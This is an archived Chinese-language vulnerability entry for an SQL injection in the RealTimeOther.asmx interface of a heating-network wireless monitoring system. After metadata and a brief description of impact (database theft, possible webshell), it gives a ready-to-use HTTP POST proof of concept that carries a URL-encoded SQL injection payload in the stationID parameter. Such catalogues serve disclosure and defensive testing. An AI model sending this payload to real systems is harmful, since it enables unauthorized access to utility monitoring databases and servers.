---
title: 热网无线监测系统 RealTimeOther.asmx 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 热网无线监测系统
published: '2025-08-14'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9909.html
biupoc_url: https://poc.biu.life/ti/oUoTWA524Fj9s8Gz-bjIYRCw09kKWu0h8a42oNhznhjXme-9LCkjDu7lhMGhPtYgTCLbU09noZIS93OFeeIGAhzV6r-Fzfci-gEUl5WL0vf0zd3wQ6gjDZ16z7U
references:
- https://cn-sec.com/archives/5055174.html
- https://www.ddpoc.com/DVB-2025-9909.html
- https://security.zone.ci/secarticles/wx/504507.html
- https://www.gm7.org/archives/47548
- https://cn-sec.com/archives/tag/realtimeother-asmx
- https://www.ddpoc.com/DVB-2024-7379.html
- https://cn-sec.com/archives/2916120.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%83%AD%E7%BD%91%E6%97%A0%E7%BA%BF%E7%9B%91%E6%B5%8B%E7%B3%BB%E7%BB%9F/%E7%83%AD%E7%BD%91%E6%97%A0%E7%BA%BF%E7%9B%91%E6%B5%8B%E7%B3%BB%E7%BB%9FSystemManager.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 热网无线监测系统 RealTimeOther.asmx 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oUoTWA524Fj9s8Gz-bjIYRCw09kKWu0h8a42oNhznhjXme-9LCkjDu7lhMGhPtYgTCLbU09noZIS93OFeeIGAhzV6r-Fzfci-gEUl5WL0vf0zd3wQ6gjDZ16z7U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：热网无线监测系统
- **收录日期**：2025-08-14
- **PoC 状态**：Public

## 描述

热网无线监测系统 RealTimeOther.asmx 接口处存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
POST /DataSrvs/RealTimeOther.asmx/ChangeStationToOld HTTP/1.1
Host:
Content-Type: application/x-www-form-urlencoded; charset=UTF-8

stationID=%28SELECT+CHAR%28113%29%2BCHAR%28106%29%2BCHAR%28112%29%2BCHAR%28120%29%2BCHAR%28113%29%2B%28CASE+WHEN+%289253%3D9253%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%2BCHAR%28113%29%2BCHAR%2898%29%2BCHAR%28112%29%2BCHAR%28106%29%2BCHAR%28113%29%29
```

独立文件：[`pocs/2025/2025_热网无线监测系统-realtimeother-asmx-存在sql注入漏洞.http`](../../pocs/2025/2025_热网无线监测系统-realtimeother-asmx-存在sql注入漏洞.http)


## 参考链接

- https://cn-sec.com/archives/5055174.html
- https://www.ddpoc.com/DVB-2025-9909.html
- https://security.zone.ci/secarticles/wx/504507.html
- https://www.gm7.org/archives/47548
- https://cn-sec.com/archives/tag/realtimeother-asmx
- https://www.ddpoc.com/DVB-2024-7379.html
- https://cn-sec.com/archives/2916120.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%83%AD%E7%BD%91%E6%97%A0%E7%BA%BF%E7%9B%91%E6%B5%8B%E7%B3%BB%E7%BB%9F/%E7%83%AD%E7%BD%91%E6%97%A0%E7%BA%BF%E7%9B%91%E6%B5%8B%E7%B3%BB%E7%BB%9FSystemManager.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
